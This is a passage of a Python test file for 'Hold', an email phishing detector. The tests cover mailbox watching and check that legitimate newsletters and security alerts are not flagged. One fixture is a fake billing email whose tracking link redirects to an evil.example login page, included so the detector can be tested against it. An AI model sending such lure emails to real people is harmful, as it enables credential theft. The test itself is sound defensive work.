            return ("BYE", [b""])

    team = Team(tmp_path / "mailall", b"a" * 32)
    org, owner = team.create_org("All Mail Co", "Owner", "owner@allmail.co", "strongpass1")
    hold = Hold(tmp_path / "mailall", online=False)
    team.add_mailbox_watch(owner, "Old inbox", "imap.gmail.com", 993, "owner@gmail.com", "abcdefghijklmnop", scope="all")
    w = team.watch_raw(team.watchers(org["id"])[0]["id"])
    assert w["config_data"]["scope"] == "all"
    raw_mail = raw("real-payment-lure.eml")
    mails = {i: raw_mail for i in range(1, 23)}
    fake = FakeIMAP(mails)
    res = run_watch(hold, team, org, w, imap_factory=lambda cfg: fake)
    assert fake.searches == ["ALL"]
    assert res["checked"] == 20 and res["older_left"] == 2
    assert team.usage(org["id"])["checks_used"] == 20
    assert "older mail left" in team.watchers(org["id"])[0]["last_message"]
    w2 = team.watch_raw(w["id"])
    res2 = run_watch(hold, team, org, w2, imap_factory=lambda cfg: fake)
    assert res2["checked"] == 2 and res2["older_left"] == 0
    assert "All mail checked." in team.watchers(org["id"])[0]["last_message"]
    res3 = run_watch(hold, team, org, team.watch_raw(w["id"]), imap_factory=lambda cfg: fake)
    assert res3["checked"] == 0


def test_watch_mail_page_lists_mail_and_checks_one(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app
    from hold import watches as watches_mod

    class FakeIMAP:
        def __init__(self, mails):
            self.mails = mails
        def select(self, box):
            return ("OK", [b"1"])
        def uid(self, cmd, *args):
            if cmd == "search":
                return ("OK", [b" ".join(str(k).encode() for k in sorted(self.mails))])
            if cmd == "fetch":
                uid = int(args[0])
                if uid in self.mails:
                    return ("OK", [(b"1 (RFC822)", self.mails[uid])])
            return ("OK", [b""])
        def logout(self):
            return ("BYE", [b""])

    raw_mail = open("demo/real-payment-lure.eml", "rb").read()
    mails = {i: raw_mail for i in range(1, 71)}
    monkeypatch.setattr(watches_mod, "_connect_imap", lambda cfg: FakeIMAP(mails))
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    tok = _csrf(c.get("/team").text)
    r = c.post("/team/signup", data={"org_name": "Picker Co", "name": "Owner", "email": "owner@picker.co",
                                    "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/team/watches")
    assert "myaccount.google.com/apppasswords" in page.text
    assert 'value="imap.gmail.com"' in page.text and 'value="993"' in page.text
    tok = _csrf(page.text)
    r = c.post("/team/watches/mailbox", data={"label": "Gmail", "host": "imap.gmail.com", "port": "993",
                                             "username": "owner@gmail.com", "password": "abcdefghijklmnop",
                                             "scope": "all", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/team/watches")
    assert "Check any mail" in page.text and "All mail" in page.text
    import re as _re
    wid = _re.search(r"/team/watches/(\d+)/mail", page.text).group(1)
    mail_page = c.get("/team/watches/%s/mail?page=4&q=Invoice" % wid)
    assert mail_page.status_code == 200
    assert "Check with Hold" in mail_page.text
    assert "Page 4 of 4" in mail_page.text
    assert "Status Update" in mail_page.text or "Invoice" in mail_page.text
    tok = _csrf(mail_page.text)
    r = c.post("/team/watches/%s/mail/check" % wid,
               data={"csrf_token": tok, "uid": "65", "page": "4", "q": "Invoice"}, follow_redirects=False)
    assert r.status_code == 303 and "msg=" in r.headers["location"] and "case=" in r.headers["location"]
    assert "page=4" in r.headers["location"] and "q=Invoice" in r.headers["location"]
    result_page = c.get(r.headers["location"])
    assert result_page.status_code == 200
    assert "Page 4 of 4" in result_page.text
    assert 'data-title="Hold result:' in result_page.text
    assert 'data-report-url="/case/' in result_page.text
    assert 'data-pdf-url="/case/' in result_page.text
    assert 'data-autoclose="false"' in result_page.text
    alerts = c.get("/team/alerts")
    assert alerts.status_code == 200 and ("HOLD" in alerts.text or "CHECK" in alerts.text)
    # a bad uid is refused cleanly and keeps the page
    r = c.post("/team/watches/%s/mail/check" % wid,
               data={"csrf_token": tok, "uid": "999", "page": "4", "q": "Invoice"}, follow_redirects=False)
    assert r.status_code == 303 and "err=" in r.headers["location"] and "page=4" in r.headers["location"]


def test_signup_notice_is_off_without_env(monkeypatch):
    from hold import mailer
    monkeypatch.delenv("HOLD_SIGNUP_NOTICE_EMAIL", raising=False)
    called = []
    monkeypatch.setattr(mailer, "send_email", lambda *a, **k: called.append(1) or {"sent": True})
    out = mailer.send_signup_notice({"name": "X", "id": "ORG-1"}, {"email": "a@b.co"})
    assert out["sent"] is False and not called


def test_brevo_security_alert_is_recognised_as_legitimate():
    raw = b"""From: Brevo <account-alerts@t.brevo.com>
Reply-To: contact@brevo.com
Return-Path: <bounces-338770@gb.d.sender-sib.com>
To: owner@example.com
Subject: Security Alert: Verify a new IP
Date: Mon, 07 Dec 2026 01:03:09 GMT
Content-Type: text/plain; charset=utf-8

Security Alert: Verify a new IP

Someone tried to use your organization account and make an API call with an IP address you have never used before. If you do not recognize this activity, you must change your API keys immediately. If it was you, make sure to authorize this new IP address.

No, change API Keys: https://app.brevo.com/security/authorize
Yes, authorize the new IP address: https://beeag.r.tsp1-brevo.net/tr/click/abc
Contact us: https://www.sendinblue.com/contact/
"""
    from hold import engine as engine_mod
    r = analyze(raw, suppliers=[], own_domains=[], online=False)
    codes = [f["code"] for f in r["findings"]]
    assert r["verdict"] == "OK"
    assert "credential_lure" not in codes
    assert engine_mod._benign_link_domain("beeag.r.tsp1-brevo.net")
    assert engine_mod._benign_link_domain("www.sendinblue.com")
    assert engine_mod._benign_link_domain("img.mailinblue.com")


def test_brevo_api_key_alert_with_tracking_links_is_legitimate(monkeypatch):
    from hold import engine as engine_mod
    _pass_auth(monkeypatch, engine_mod)
    msg = (
        b"From: Brevo <account-alerts@t.brevo.com>\r\n"
        b"Reply-To: contact@brevo.com\r\n"
        b"Return-Path: <bounces-338770@gb.d.sender-sib.com>\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: [Brevo] A new API key has been created in your account\r\n"
        b"Date: Thu, 17 Dec 2026 04:23:04 GMT\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>A new API key has been created in your account.</p>"
        b"<p>If this wasn't you, reset your password now: "
        b'<a href="https://bcbiefcj.r.af.d.sendibt2.com/tr/cl/abc">Reset password</a></p>'
        b'<p><a href="https://app.brevo.com/security">Open Brevo settings</a></p>'
    )
    r = engine_mod.analyze(msg, suppliers=[], own_domains=[], online=True)
    codes = [f["code"] for f in r["findings"]]
    assert r["verdict"] == "OK", r["findings"]
    assert "credential_lure" not in codes
    assert engine_mod._benign_link_domain("bcbiefcj.r.af.d.sendibt2.com")
    assert engine_mod._benign_link_domain("img.mailin.fr")


def test_hold_own_alert_uses_receiver_auth_when_local_check_fails(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    monkeypatch.setattr(engine, "check_spf", lambda *a, **k: {"result": "none", "domain": "", "record": "", "detail": "", "checked_ip": ""})
    monkeypatch.setattr(engine, "check_dkim", lambda *a, **k: {"status": "fail", "domain": "", "selector": "", "detail": "", "signatures": 1})
    monkeypatch.setattr(engine, "check_dmarc", lambda *a, **k: {"found": False, "policy": "", "pass": False, "detail": "", "aligned_spf": False, "aligned_dkim": False, "record": "", "domain": "", "rua": ""})
    msg = (
        b"From: Hold <odunayoawoyo@12184529.brevosend.com>\r\n"
        b"Reply-To: Hold <odunayoawoyo@gmail.com>\r\n"
        b"Authentication-Results: mx.google.com; dkim=pass header.i=@12184529.k1.brevosend.com; spf=pass smtp.mailfrom=bounces@hb.d.sender-sib.com; dmarc=pass header.from=brevosend.com\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: [Hold] HOLD email: [Brevo] A new API key has been created in your account\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b'<p><a href="https://bcbiefcj.r.af.d.sendibt3.com/tr/cl/xyz">Open in Hold</a></p>'
    )
    r = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    assert r["own_mail"] is True
    assert r["verdict"] == "OK" and r["score"] == 0 and r["findings"] == []


def test_mailbox_picker_paginates_and_searches(monkeypatch):
    from hold import watches as watches_mod

    class FakeIMAP:
        def select(self, box):
            return ("OK", [b"1"])
        def uid(self, cmd, *args):
            if cmd == "search":
                if len(args) >= 6 and args[1] == "OR":
                    q = args[3].strip('"').lower()
                    ids = [i for i in range(1, 36) if q in ("subject %02d" % i)]
                    return ("OK", [b" ".join(str(i).encode() for i in ids)])
                return ("OK", [b" ".join(str(i).encode() for i in range(1, 36))])
            if cmd == "fetch":
                uid = int(args[0])
                raw = ("From: Sender%02d <s%02d@example.com>\r\nSubject: Subject %02d\r\nDate: Mon, 07 Dec 2026 01:03:09 GMT\r\n\r\n" % (uid, uid, uid)).encode()
                return ("OK", [(b"1 (BODY[HEADER.FIELDS (FROM SUBJECT DATE)])", raw)])
            return ("OK", [b""])
        def logout(self):
            return ("BYE", [b""])

    conn = FakeIMAP()
    page = watches_mod._mailbox_page(conn, 2, 20, "")
    assert page["total"] == 35 and page["pages"] == 2 and page["page"] == 2 and len(page["messages"]) == 15
    found = watches_mod._mailbox_page(conn, 1, 20, "subject 07")
    assert found["total"] == 1 and found["messages"][0]["subject"] == "Subject 07"


def test_paystack_bento_marketing_email_is_ok(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    msg = (
        b"From: Paystack <hello@m.paystack.com>\r\n"
        b"Reply-To: support@paystack.com\r\n"
        b"To: owner@example.com\r\n"
        b"List-Unsubscribe: <mailto:unsubscribe@example.com>\r\n"
        b"Subject: Do more with the Paystack merchant app\r\n"
        b"Date: Thu, 17 Dec 2026 10:01:44 +0000\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Hello Emmanuel, use the Paystack merchant app to accept payments and manage your business.</p>"
        b"<p>If you're yet to download it, simply sign in with your existing Paystack account once you've installed the app.</p>"
        b"<p>Additional payment methods include bank transfers, SnapScan, and Scan to Pay in South Africa, and Zap in Nigeria.</p>"
        b'<p><a href="https://metrics.sentbybento.com/proxy/tracking/emails/abc/click?signature=def&url=https%3A%2F%2Fpaystack.com%2Fblog">Read the Paystack app update</a></p>'
        b'<p><a href="https://app.bentonow.com/sites/site/visitors/unsubscribe">Unsubscribe</a></p>'
    )
    monkeypatch.setattr(engine, "inspect_link", lambda url, **kw: {
        "url": url, "final_url": "", "checked": True, "findings": [], "filename": "",
        "content_type": "text/html", "note": ""})
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    codes = {f["code"] for f in report["findings"]}
    assert report["verdict"] == "OK", report["findings"]
    assert "credential_lure" not in codes
    assert "link_mismatch" not in codes
    assert "qr_payment" not in codes
    assert not engine._benign_link_domain("metrics.sentbybento.com")
    assert not engine._benign_link_domain("app.bentonow.com")
    assert all(not l["mismatch"] for l in report["links"])
    assert any(l["target_domain"] == "paystack.com" for l in report["links"])


def test_bento_tracking_link_to_unknown_domain_is_flagged():
    from hold import engine
    msg = (
        b"From: Acme Billing <billing@acme.com>\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: Confirm your payment\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Please sign in to confirm your payment.</p>"
        b'<p><a href="https://metrics.sentbybento.com/proxy/tracking/emails/abc/click?signature=def&url=https%3A%2F%2Fevil.example%2Flogin">Sign in</a></p>'
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=False)
    codes = {f["code"] for f in report["findings"]}
    assert "link_mismatch" in codes, report["findings"]
    assert "credential_lure" in codes, report["findings"]
    assert any(l["mismatch"] and l["target_domain"] == "evil.example" for l in report["links"])


def test_uba_locale_newsletter_with_security_footer_is_not_held(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    msg = (
        b"From: UBA LOCALE <UBALocale@ubagroup.com>\r\n"
        b"Reply-To: ubalocale@ubagroup.com\r\n"
        b"To: owner@example.com\r\n"
        b"List-Unsubscribe: <mailto:unsubscribe@ubagroup.com>\r\n"
        b"Subject: Matchday at UBA Local\xc3\xa8: Watch Arsenal Vs Man Utd Live Tomorrow\r\n"
        b"Message-ID: <uba-locale@ubagroup.com>\r\n"
        b"Date: Sat, 19 Dec 2026 19:59:08 +0100\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Dear Customer,</p><p>Matchday at UBA Local\xc3\xa8. Watch Arsenal Vs Man Utd live tomorrow.</p>"
        b'<p><a href="https://panela.ubagroup.com/vtrack?clientid=53487&amp;ul=abc">Click here</a></p>'
        b'<p>Chat with us on Leo: <a href="http://m.me/ubachatbanking">http://m.me/ubachatbanking</a></p>'
        b"<p>Please note that UBA will NEVER ask for personal banking information such as card details (CVV), PIN, Password, Secure Passcode, or Token number. "
        b"If your card is compromised, call our Fraud Helpline.</p>"
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    codes = {f["code"] for f in report["findings"]}
    assert report["verdict"] == "OK", report["findings"]
    assert "credential_lure" not in codes
    assert "link_mismatch" not in codes
    assert "link_login_page" not in codes
    assert "generic_greeting" not in codes


def test_moneylion_bulk_email_with_onelink_and_footer_warning_is_not_held(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    monkeypatch.setattr(engine, "inspect_link", lambda url, **kw: {
        "url": url, "final_url": "", "checked": True, "findings": [], "filename": "",
        "content_type": "text/html", "note": ""})
    msg = (
        b"From: MoneyLion Partner <partners@iemail.moneylion.com>\r\n"
        b"Reply-To: no-reply@moneylion.com\r\n"
        b"To: owner@example.com\r\n"
        b"List-Unsubscribe: <mailto:unsubscribe@moneylion.com>\r\n"
        b"Subject: Awoyo, claim available loan offers.\r\n"
        b"Message-ID: <moneylion@iemail.moneylion.com>\r\n"
        b"Date: Sat, 19 Dec 2026 15:04:51 +0000\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Hey Awoyo,</p><p>You have personal loan offers waiting.</p>"
        b'<p><a href="https://moneylion.onelink.me/3v37/xzg0f84z">Open the app</a></p>'
        b'<p><a href="https://moneylion.onelink.me/3v37/9dva9yg8">See your offers</a></p>'
        b"<p>Never share your password with anyone. This advertising email was sent to you because you have a MoneyLion account.</p>"
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    codes = {f["code"] for f in report["findings"]}
    assert report["verdict"] == "OK", report["findings"]
    assert "credential_lure" not in codes
    assert "link_mismatch" not in codes
    assert all(not l["mismatch"] for l in report["links"] if "onelink.me" in l["domain"])


def test_password_warning_does_not_become_credential_lure_with_other_domain_link():
    from hold import engine
    msg = (
        b"From: Bank Alerts <alerts@bank.example>\r\n"
        b"To: owner@example.com\r\n"
        b"Subject: Security update\r\n"
        b"Message-ID: <warning@bank.example>\r\n"
        b"Date: Sat, 19 Dec 2026 15:04:51 +0000\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Never share your password or PIN with anyone.</p>"
        b'<p><a href="https://example.org/security">Read our security guide</a></p>'
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=False)
    codes = {f["code"] for f in report["findings"]}
    assert "credential_lure" not in codes, report["findings"]
    assert "link_mismatch" in codes, report["findings"]


def test_wordpress_studio_newsletter_is_not_held(monkeypatch):
    from hold import engine
    _pass_auth(monkeypatch, engine)
    monkeypatch.setattr(engine, "inspect_link", lambda url, **kw: {
        "url": url, "final_url": "", "checked": True, "findings": [], "filename": "",
        "content_type": "text/html", "note": ""})
    msg = (
        b"From: WordPress.com <developers@wordpress.com>\r\n"
        b"Reply-To: developers@wordpress.com\r\n"
        b"To: owner@example.com\r\n"
        b"List-Unsubscribe: <mailto:unsubscribe@wordpress.com>\r\n"
        b"Subject: WordPress Studio 2.7: edit your live site and more\r\n"
        b"Message-ID: <wordpress-studio@wordpress.com>\r\n"
        b"Date: Thu, 17 Dec 2026 14:32:47 +0000\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b"<p>Sign in to WordPress Studio to edit your live site.</p>"
        b'<p><a href="https://wordpress.studio">Get WordPress Studio 2.7</a></p>'
        b'<p><a href="https://wordpress.studio/docs/changelog/">Read the full changelog</a></p>'
    )
    report = engine.analyze(msg, suppliers=[], own_domains=[], online=True)
    codes = {f["code"] for f in report["findings"]}
    assert report["verdict"] == "OK", report["findings"]
    assert "credential_lure" not in codes
    assert "link_mismatch" not in codes
